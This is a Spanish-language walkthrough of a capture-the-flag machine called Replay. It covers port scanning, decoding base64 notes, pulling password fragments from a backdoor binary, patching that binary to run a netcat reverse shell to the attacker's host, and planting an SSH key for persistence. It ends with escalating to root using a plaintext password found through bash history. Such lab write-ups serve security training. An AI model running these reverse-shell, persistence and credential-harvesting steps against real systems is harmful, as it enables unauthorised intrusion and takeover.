
Primer nmap:

	root@kali:~# nmap -A 172.31.255.105
	Starting Nmap 7.70SVN ( https://nmap.org ) at 2019-04-24 19:33 CEST
	Nmap scan report for 172.31.255.105
	Host is up (0.00035s latency).
	Not shown: 998 closed ports
	PORT   STATE SERVICE VERSION
	22/tcp open  ssh     OpenSSH 7.4p1 Debian 10+deb9u4 (protocol 2.0)
	80/tcp open  http?
	MAC Address: 6C:40:08:BB:1C:56 (Apple)
	Device type: general purpose
	Running: Linux 3.X|4.X
	OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
	OS details: Linux 3.2 - 4.9
	Network Distance: 1 hop
	Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

	TRACEROUTE
	HOP RTT     ADDRESS
	1   0.35 ms 172.31.255.105

	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 8.86 seconds

Encontramos el puerto 1337 abierto:

	root@kali:~# nmap -p- 172.31.255.105
	Starting Nmap 7.70SVN ( https://nmap.org ) at 2019-04-24 19:35 CEST
	Nmap scan report for 172.31.255.105
	Host is up (0.00013s latency).
	Not shown: 65532 closed ports
	PORT     STATE SERVICE
	22/tcp   open  ssh
	80/tcp   open  http
	1337/tcp open  waste
	MAC Address: 6C:40:08:BB:1C:56 (Apple)

	Nmap done: 1 IP address (1 host up) scanned in 9.42 seconds
	root@kali:~# 


Si accedemos al puerto web:

	root@kali:~# curl 172.31.255.105
	<!-- P1:qGQjwO4h6g  -->
	<style>
	body{
	background-color: coral;
	}
	@font-face{
	font-family: "cool";
	src: url('/files/cool.ttf')
	}
	body{
	font-family: cool;
	}
	.color_txt{
	color:purple;
	}
	.color_title{
	color:pink
	}
	</style>
	<body>
	<span class="color_title">
	<h1>
	<img src="/media/welcome.gif"></img>
	Bob's Website
	</h1>
	</span>
	<img src="/media/palm.gif"></img>
	<img src="/media/palm.gif"></img>
	<img src="/media/bob.png"></img>
	<img src="/media/palm.gif"></img>
	<img src="/media/palm.gi"></img>
	<img src="/media/palm.gif"></img>
	<img src="/media/palm.gf"></img>
	<img src="/media/palm.gf"></img>
	<img src="/media/palm.gf"></img>
	<img src="/media/palm.gf"></img>
	<br>
	<span class="color_txt">
	<p>
	This is my website that I made by myself. I have several years of experience managing and creating IT systems. If you are interested in hiring
	me you can find <a href="/files/CV.odt"> my CV here.</a> If after reading my CV you are still interested in hiring me then you can contact me
	on my email: bob295018409@gmail.com
	</p>
	</span>
	<img src="/files/myITTeam.png"> </img>
	</body>

Dentro del CV encontramos lo siguiente:

	Bob Highsmith
	254 East Street 
	Texas    
	45-532-1205  
	bob295018409@gmail.com

	WORK HISTORY
	Academic Experience
	    • IT Teaching Assistant, Atlantic Highschool, Boston
	      Work Experience
	    • IT Support, Tech Solutions Ltd, New York
	    • I know how to program in Visual Basic, php, html, css, python, bash, batch
	    • Head IT, Milburg Highschool, Texas
	LANGUAGES
	English: Native Language


En el código fuente de la web:

	<!-- P1:qGQjwO4h6g  -->

Intento introducirlo contra el puerto 1337:

	root@kali:/usr/local/src/Osmedeus# telnet 172.31.255.105 1337
	Trying 172.31.255.105...
	Connected to 172.31.255.105.
	Escape character is '^]'.

	CH1:
	qGQjwO4h6g




Con nikto encontramos un .zip en el servidor web:

	root@kali:~# nikto --host 172.31.255.105
	- Nikto v2.1.6
	---------------------------------------------------------------------------
	+ Target IP:          172.31.255.105
	+ Target Hostname:    172.31.255.105
	+ Target Port:        80
	+ Start Time:         2019-04-24 19:40:41 (GMT2)
	---------------------------------------------------------------------------
	+ Server: Apache/2.4.25 (Debian)
	+ Server leaks inodes via ETags, header found with file /, fields: 0x430 0x57c5a1a9d26e8 
	+ The anti-clickjacking X-Frame-Options header is not present.
	+ The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
	+ The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type
	+ No CGI Directories found (use '-C all' to force check all possible dirs)
	+ Entry '/bob_bd.zip' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Allowed HTTP Methods: GET, HEAD, POST, OPTIONS 
	+ OSVDB-3268: /files/: Directory indexing found.
	+ OSVDB-3092: /files/: This might be interesting...
	+ OSVDB-3233: /icons/README: Apache default file found.
	+ 7536 requests: 0 error(s) and 9 item(s) reported on remote host
	+ End Time:           2019-04-24 19:40:56 (GMT2) (15 seconds)
	---------------------------------------------------------------------------
	+ 1 host(s) tested


	      *********************************************************************
	      Portions of the server's headers (Apache/2.4.25) are not in
	      the Nikto database or are newer than the known string. Would you like
	      to submit this information (*no server specific data*) to CIRT.net
	      for a Nikto update (or you may email to sullo@cirt.net) (y/n)? n

	root@kali:~# 

Con osmedeus escaneamos los directorios del servidor web:


	[13:02:34] 301 -  316B  - /files  ->  http://172.31.255.105/files/                                                
	[13:02:34] 200 -    1KB - /files/
	[13:02:35] 200 -    1KB - /index.html
	[13:02:36] 301 -  316B  - /media  ->  http://172.31.255.105/media/                                      
	[13:02:38] 200 -   36B  - /robots.txt

Descargamos el archivo bob_bd.zip:


	root@kali:/tmp# wget http://172.31.255.105/bob_bd.zip
	--2019-04-25 14:19:07--  http://172.31.255.105/bob_bd.zip
	Connecting to 172.31.255.105:80... connected.
	HTTP request sent, awaiting response... 200 OK
	Length: 63784 (62K) [application/zip]
	Saving to: ‘bob_bd.zip’

	bob_bd.zip                             100%[===========================================================================>]  62,29K  --.-KB/s    in 0s      

	2019-04-25 14:19:07 (579 MB/s) - ‘bob_bd.zip’ saved [63784/63784]



Al descomprimirlo encontramos dos archivos:

	root@kali:/tmp/bob_bd# ls -liath
	total 236K
	1621642 drwxr-xr-x  2 root root 4,0K abr 25 14:32 .
	3538945 drwxrwxrwt 32 root root 4,0K abr 25 14:30 ..
	 668144 -rw-r--r--  1 root root  63K dic  7 01:29 bob_bd.zip
	1621654 -rwxr-xr-x  1 root root 1,2K dic  7 01:21 changelog.txt
	1621656 -rwxr-xr-x  1 root root 158K dic  6 12:48 client.bin

El contenido del fichero changelog:

	root@kali:/tmp/bob_bd# cat changelog.txt
	Changelog:

	RG9uJ3QgZm9yZ2V0CgpQClMtPkItPkMtPkQtPlMKQy0+Qi0+UwpDLT5FLT5T
	-----------------------
	Don't forget

	P
	S->B->C->D->S
	C->B->S
	C->E->S
	-----------------------
	Next Update:
	+ Add ASCII art
	+ Fix bug where sometimes the backdoor fails to connect (fixed by reopening client.bin)
	+ Add ablilty to be able to send more than hardcoded commands again (removed because of beefing up of security)


	V4 [*clink* *clink* You will never be able to penetrate my defenses!]:
	+ Backdoor will execute any command, too bad it only sends one hardcoded command :P (gonna have to add an input onto client)
	+ Security beefed up bet no one can get through this, XOR and b64 is king

	RW5kIG9mIGxvZw==

	V3 [All wrapped up in a neat bow]:
	+ Added a cool security challenge system to stop hackers
	+ I am now compiling the python file into .bins
	+ Added b64 system to improve security
	Ti5ULlMgQWRkZWQgMm5kIGhhbGYgb2YgcGFzc3dvcmQgaW50byB0aGUgYmFja2Rvb3Igc28gaWYgeW91IGZvcmdldCB0aGF0J3Mgd2hlcmUgaXQgaXMgZnVydHVyZSBtZS4gRW5kIG9mIGxvZw==
	-----------------------------------------------------	
	N.T.S Added 2nd half of password into the backdoor so if you forget that's where it is furture me. End of log

	V2 [The no go zone]:
	+ Added b64 support
	+ Added password check (validated by server)
	RW5kIG9mIGxvZw==

	V1 [And then there was light]:
	+ I made a backdoor :D
	+ Now I can access my server from anywhere without using ssh
	RW5kIG9mIGxvZw==


Convertimos a ASCI:

	# echo RG9uJ3QgZm9yZ2V0CgpQClMtPkItPkMtPkQtPlMKQy0+Qi0+UwpDLT5FLT5T | base64 -d 
	Don't forget

	P
	S->B->C->D->S
	C->B->S
	C->E->S

Realizamos lo mismo:

	echo RW5kIG9mIGxvZw== | base64 -d 
	End of log

	root@kali:/usr/local/src/Osmedeus# echo Ti5ULlMgQWRkZWQgMm5kIGhhbGYgb2YgcGFzc3dvcmQgaW50byB0aGUgYmFja2Rvb3Igc28gaWYgeW91IGZvcmdldCB0aGF0J3Mgd2hlcmUgaXQgaXMgZnVydHVyZSBtZS4gRW5kIG9mIGxvZw== | base64 -d
	N.T.S Added 2nd half of password into the backdoor so if you forget that's where it is furture me. End of logroot@kali:/usr/local/src/Osmedeus# 

	root@kali:/tmp/bob_bd# strings client.bin 

	/home/c0rruptedb1t/MEGA/Projects And Operations/Project Replay/scripts/client.pydataIP: outputAF_INETEnter Password: sendmsgkeyencodexornotes00admincmd;ech
	o Hello World, you are currently running as: ;whoamidecodestring--=======NOTES=======-- +Buy new milk (the current one is chunky) +2nd half of password is:
	 h0TAIRNXuQcDu9Lqsyul +Find a new job +Call mom =====[END]=====commandlettersrecvoschoicesystem-= TERMINATING CONNNECTION =- 
	client_socketrandominputstrclearraw_inputCommand to be executed: replacejointimebase64
	?exit1230012300admincmd;SOCK_STREAMconnectsleepoutdataappendXORtmpAttempting to connect...(
	Definitely the password I swear -> password123 <- Definitely the password I sweartypesbye<module>encodestringnumsHello there you're not being naughty are y
	ou? bob_pass123456789rblensumiterlongnameopenreadreprsitelevelrangeformatlocalsxrange__all____cmp____doc__compileglobalsinspect__dict____exit____file____it

	h0TAIRNXuQcDu9Lqsyul
	qGQjwO4h6g

Utilizando el password hemos encontrado en el codigo fuente de la web y el que hemos encontrado dentro del propio binario, si los unimos encontramos encontramos el password:


	IP: 172.31.255.105
	Enter Password: qGQjwO4h6gh0TAIRNXuQcDu9Lqsyul
	Command to be executed: echo Hello World, you are currently running as: ;whoami

	CH1:
	Attempting to connect...


	CH1:PASS

	CH2:OXVIak0yNGluWG4xTkZva0loem5haWsyb0VSTkNYTUdGam02d2JrTERCSVloZndIV2RBSzcwQUFH
	NlFj



	CH2:PASS

	CH3: 


	 CH3:PASS 

	 -= Access Granted =- 

	 Welcome Back Admin 
	 Press Ctrl+C To Close Connection 
	 Enter a Command: 

	Hello World, you are currently running as:
	bob

	 Command Executed


Modificamos el binario con un editor hexadecimal, okteta por ejemplo. Para ver si tenemos instalado wget y nc, es importante que conservemos el mismo número de caracteres:

	echo ::: ;which wget ;which nc ;id ;id ;id ;pwd

RESULT:

	IP: 172.31.255.105
	Enter Password: qGQjwO4h6gh0TAIRNXuQcDu9Lqsyul
	Command to be executed: echo ::: ;which wget ;which nc ;id ;id ;id ;pwd ;whoami

	CH1:
	Attempting to connect...


	CH1:PASS

	CH2:ZWx3dzd6aVlrRkkzZTB5UFlNMldKbkUyTVRNWEZSdXh6YWJDOW9JbUdDYTZMaDRWcnNKV2EyMlR3
	NlRW



	CH2:PASS

	CH3: 


	 CH3:PASS 

	 -= Access Granted =- 

	 Welcome Back Admin 
	 Press Ctrl+C To Close Connection 
	 Enter a Command: 

	:::
	/usr/bin/wget
	/bin/nc
	uid=1000(bob) gid=1000(bob) groups=1000(bob),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev),108(netdev),114(bluetooth),115(lpadmin),119(scanner)
	uid=1000(bob) gid=1000(bob) groups=1000(bob),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev),108(netdev),114(bluetooth),115(lpadmin),119(scanner)
	uid=1000(bob) gid=1000(bob) groups=1000(bob),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev),108(netdev),114(bluetooth),115(lpadmin),119(scanner)
	/root
	bob

Ahora que sabemos netcat se encuentra instalado, vamos a editar el binario para realizar una reverse shell:

	cmd;echo : ;nc -nv 172.31.255.129 5 -e /bin/sh ;pwd
	
Ponemos a escuchar el servidor de netcat:

	root@kali:~# nc -vlp 5

Y ejecutamos 

	IP: 172.31.255.105
	Enter Password: qGQjwO4h6gh0TAIRNXuQcDu9Lqsyul
	Command to be executed: echo : ;nc -nv 172.31.255.129 5 -e /bin/sh ;pwd ;whoami

	CH1:
	Attempting to connect...


	CH1:PASS

	CH2:WGhmREw1Z3NGWXhpbHJJemlqdmdJbllKR0xROWdBSVVpTDV0c3dBNExzeHpDZXlQY3hub1V6dXZT
	YmRY



	CH2:PASS

	CH3: 



	 CH3:PASS 

	 -= Access Granted =- 

	 Welcome Back Admin 
	 Press Ctrl+C To Close Connection 
	 Enter a Command: 

Si volvemos a la shell de netcat, vemos que se ha abierto una shell:

	root@kali:~# nc -vlp 5
	listening on [any] 5 ...
	172.31.255.105: inverse host lookup failed: Unknown host
	connect to [172.31.255.129] from (UNKNOWN) [172.31.255.105] 48594


Abrimos una shell con python:

	python -c 'import pty;pty.spawn("/bin/bash")'

Copiamos nuestra key ssh al usuario bob para poder trabajar más cómodamente:

	  232  cd /home/bob/
	  235  mkdir .ssh
	  238  echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDVJZeFL8s25vndmwu3tahDcRXLuRm3DCpSER0x10bK3SIa53CZ319n2h/vKOBHvELdTvxyWf4VOQUUydkF7SJSHzvMaT94TBMqcM2noOfe0DZiU6QefyQr22Nvop+AOaNd/EXjqBwIjMUQoNWPpPygJ3Vq3xzcU9+QSg1FexYrEo5gmDYMbH0zgaZlAWhHSdYhSWVGCjrc7s5tfESqtqwXb4K96Xb4lK2SfmVnWot0zOrndjE4ckUYcoWMogB22KCKltsBiwscpSy6dpOEJOFsDF1urWerUV4N0uU3POtNI7DE1m+aAp/FIMsd9du3puvS2adcBCBeh9FGDn3IYUmT root@kali" > authorized_keys

Accedemos por SSH:

	root@kali:~# ssh -i test2 bob@172.31.255.105
	Linux replay 4.9.0-8-amd64 #1 SMP Debian 4.9.130-2 (2018-10-27) x86_64

	The programs included with the Debian GNU/Linux system are free software;
	the exact distribution terms for each program are described in the
	individual files in /usr/share/doc/*/copyright.

	Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
	permitted by applicable law.                                                
	Last login: Thu Dec  6 19:01:31 2018 from 192.168.56.1                      
	perl: warning: Setting locale failed.                                       
	perl: warning: Please check that your locale settings:                      
		LANGUAGE = (unset),                                                 
		LC_ALL = (unset),                                                   
		LC_MEASUREMENT = "es_ES.UTF-8",                                     
		LC_PAPER = "es_ES.UTF-8",                                           
		LC_MONETARY = "es_ES.UTF-8",                                        
		LC_NAME = "es_ES.UTF-8",                                            
		LC_ADDRESS = "es_ES.UTF-8",                                         
		LC_NUMERIC = "es_ES.UTF-8",                                         
		LC_TELEPHONE = "es_ES.UTF-8",                                       
		LC_IDENTIFICATION = "es_ES.UTF-8",                                  
		LC_TIME = "es_ES.UTF-8",                                            
		LANG = "en_US.UTF-8"
	    are supported and installed on your system.
	perl: warning: Falling back to a fallback locale ("en_US.UTF-8").
	 ______________________________________
	/ Try to value useful qualities in one \
	\ who loves you.                       /
	 --------------------------------------
		\   ^__^
		 \  (oo)\_______
		    (__)\       )\/\
		        ||----w |
		        ||     ||
	bob@replay:~$ 


A nivel de cron no encontramos nada interesante:


	bob@replay:~$ ls -liath /etc/cron*
	263104 -rw-r--r-- 1 root root  722 Oct  7  2017 /etc/crontab

	/etc/cron.daily:
	total 56K
	262145 drwxr-xr-x 119 root root  12K Apr 24 14:30 ..
	262350 drwxr-xr-x   2 root root 4.0K Apr 24 13:34 .
	301859 -rwxr-xr-x   1 root root  539 Nov  3 07:34 apache2
	262351 -rwxr-xr-x   1 root root 1.6K Jun 25  2018 dpkg
	263097 -rw-r--r--   1 root root  102 Oct  7  2017 .placeholder
	262866 -rwxr-xr-x   1 root root 1.5K Sep 13  2017 apt-compat
	286089 -rwxr-xr-x   1 root root  311 May 29  2017 0anacron
	262405 -rwxr-xr-x   1 root root  249 May 17  2017 passwd
	265382 -rwxr-xr-x   1 root root 1.1K Dec 13  2016 man-db
	262570 -rwxr-xr-x   1 root root  355 Oct 25  2016 bsdmainutils
	263539 -rwxr-xr-x   1 root root   89 May  5  2015 logrotate
	288653 -rwxr-xr-x   1 root root  384 Dec 12  2012 cracklib-runtime

	/etc/cron.weekly:
	total 28K
	262145 drwxr-xr-x 119 root root  12K Apr 24 14:30 ..
	263102 drwxr-xr-x   2 root root 4.0K Dec  5 23:47 .
	263103 -rw-r--r--   1 root root  102 Oct  7  2017 .placeholder
	286091 -rwxr-xr-x   1 root root  312 May 29  2017 0anacron
	265383 -rwxr-xr-x   1 root root  723 Dec 13  2016 man-db

	/etc/cron.monthly:
	total 24K
	262145 drwxr-xr-x 119 root root  12K Apr 24 14:30 ..
	263100 drwxr-xr-x   2 root root 4.0K Dec  5 23:47 .
	263101 -rw-r--r--   1 root root  102 Oct  7  2017 .placeholder
	286090 -rwxr-xr-x   1 root root  313 May 29  2017 0anacron

	/etc/cron.d:
	total 24K
	262145 drwxr-xr-x 119 root root  12K Apr 24 14:30 ..
	263095 drwxr-xr-x   2 root root 4.0K Dec  5 23:47 .
	263096 -rw-r--r--   1 root root  102 Oct  7  2017 .placeholder
	286088 -rw-r--r--   1 root root  285 May 29  2017 anacron

	/etc/cron.hourly:
	total 20K
	262145 drwxr-xr-x 119 root root  12K Apr 24 14:30 ..
	263098 drwxr-xr-x   2 root root 4.0K Dec  5 20:42 .
	263099 -rw-r--r--   1 root root  102 Oct  7  2017 .placeholder

En el crontab tampoco encontramos nada:

	bob@replay:~$ cat /etc/crontab 
	# /etc/crontab: system-wide crontab
	# Unlike any other crontab you don't have to run the `crontab'
	# command to install the new version when you edit this file
	# and files in /etc/cron.d. These files also have username fields,
	# that none of the other crontabs do.

	SHELL=/bin/sh
	PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

	# m h dom mon dow user  command
	17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
	25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
	47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
	52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
	#

Servicios que se encuentran escuchando:

	bob@replay:~$ ss -4ln
	Netid State      Recv-Q Send-Q                              Local Address:Port                                             Peer Address:Port              
	udp   UNCONN     0      0                                               *:43832                                                       *:*                  
	udp   UNCONN     0      0                                               *:68                                                          *:*                  
	udp   UNCONN     0      0                                               *:631                                                         *:*                  
	udp   UNCONN     0      0                                               *:5353                                                        *:*                  
	tcp   LISTEN     0      128                                             *:22                                                          *:*                  
	tcp   LISTEN     0      5                                       127.0.0.1:631                                                         *:*                  
	tcp   LISTEN     0      50                                              *:1337                                                        *:*                  


El script anterior lo ejecuta el usuario bob:

	bob@replay:~$ ps aux | grep bob
	bob        539  0.0  0.8 422808  8680 ?        S    Apr25   0:01 python2.7 /home/bob/Documents/listener.py


No encontramos nada a nivel de SUID:

	bob@replay:~$ find / -perm -u=s -type f 2>/dev/null
	/usr/bin/sudo
	/usr/bin/pkexec
	/usr/bin/chfn
	/usr/bin/gpasswd
	/usr/bin/newgrp
	/usr/bin/chsh
	/usr/bin/passwd
	/usr/lib/xorg/Xorg.wrap
	/usr/lib/dbus-1.0/dbus-daemon-launch-helper
	/usr/lib/policykit-1/polkit-agent-helper-1
	/usr/lib/openssh/ssh-keysign
	/usr/lib/kde4/libexec/fileshareset
	/usr/lib/eject/dmcrypt-get-device
	/usr/sbin/pppd
	/bin/ntfs-3g
	/bin/fusermount
	/bin/su
	/bin/mount
	/bin/umount
	/bin/ping

Tampoco ningún archivo con permisos de escritura para el grupo other:

	bob@replay:~$ find / -perm -o=w -type f 2>/dev/null | grep -v proc
	/sys/fs/cgroup/memory/cgroup.event_control

Revisando el history del bash del usuario bob, vemos un directorio oculto llamado ftp dentro de /home/bob/Documents:

	bob@replay:~$ cat .bash_history
	cd Documents/
	cd .ftp
	nano users.passwd 

Y dentro de este fichero:

	bob@replay:~/Documents/.ftp$ cat users.passwd 
	bob:b0bcat_1234567890:1100:1100::/ftp:/bin/false

Utilizamos este password para utilizar sudo:

	bob@replay:~/Documents/.ftp$ sudo su
	[sudo] password for bob: 
	root@replay:/home/bob/Documents/.ftp# 

